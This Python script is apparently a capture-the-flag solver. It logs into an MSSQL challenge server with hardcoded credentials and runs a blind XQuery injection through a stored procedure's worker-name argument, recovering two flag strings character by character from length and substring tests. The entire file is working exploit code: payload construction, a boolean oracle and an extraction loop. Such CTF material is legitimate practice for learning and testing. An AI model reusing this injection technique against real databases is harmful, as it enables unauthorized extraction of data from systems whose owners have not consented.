#!/usr/bin/env python3
import os
import secrets
import string
import sys
import time

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10375
USER = "worker"
PASSWORD = "NorthSec2023!"
DATABASE = "god"

PREFIX = "FLAG-"
HEX_FIRST = "0123456789abcdef"
FALLBACK = "FLAG-" + string.ascii_letters + string.digits + "_{}@#$%^&*+=:;,.?/\\|~`!()[]<>"
FALLBACK = "".join(dict.fromkeys(FALLBACK))
MAX_LEN = 60


def call_proc(cur, workername):
    cur.execute("EXEC [god].[dbo].[GetWorkerProperty] %s", (workername,))
    out = []
    while True:
        if cur.description:
            names = [c[0] for c in cur.description]
            out.extend(dict(zip(names, row)) for row in cur.fetchall())
        if not cur.nextset():
            break
    return out


def condition(cur, expr):
    payload = f'" or {expr} or "a"="b'
    result = call_proc(cur, payload)
    text = "".join(str(v) for row in result for v in row.values())
    return "<properties>" in text


def extract(cur, label, source_expr):
    value = ""
    for pos in range(1, MAX_LEN + 1):
        if not condition(cur, f"string-length({source_expr}) >= {pos}"):
            break
        if pos <= len(PREFIX):
            charset = PREFIX[pos - 1] + FALLBACK
        else:
            charset = HEX_FIRST + FALLBACK
        charset = "".join(dict.fromkeys(charset))
        found = None
        for ch in charset:
            # CHARSET intentionally excludes the double quote used by the XQuery string literal.
            if ch == '"':
                continue
            expr = f'substring({source_expr},{pos},1)="{ch}"'
            if condition(cur, expr):
                found = ch
                break
        if found is None:
            raise RuntimeError(f"{label}: no charset match at pos {pos}")
        value += found
        print(f"{label}[{pos}]={found!r} -> {value}", flush=True)
        time.sleep(0.02)
    return value


def main():
    nonce = os.environ.get("VERIFY_NONCE") or secrets.token_hex(8)
    print(f"NONCE={nonce}")
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database=DATABASE,
        login_timeout=15,
        timeout=30,
        charset="UTF-8",
    )
    cur = conn.cursor()
    flag1 = extract(cur, "flag1_sql_variable_id16", 'sql:variable("@flag")')
    flag2 = extract(cur, "flag2_temp_column_id17", 'sql:column("w.flag")')
    print(f"FLAG1={flag1}")
    print(f"FLAG2={flag2}")
    conn.close()
    if not flag1.startswith("FLAG-") or not flag2.startswith("FLAG-"):
        return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
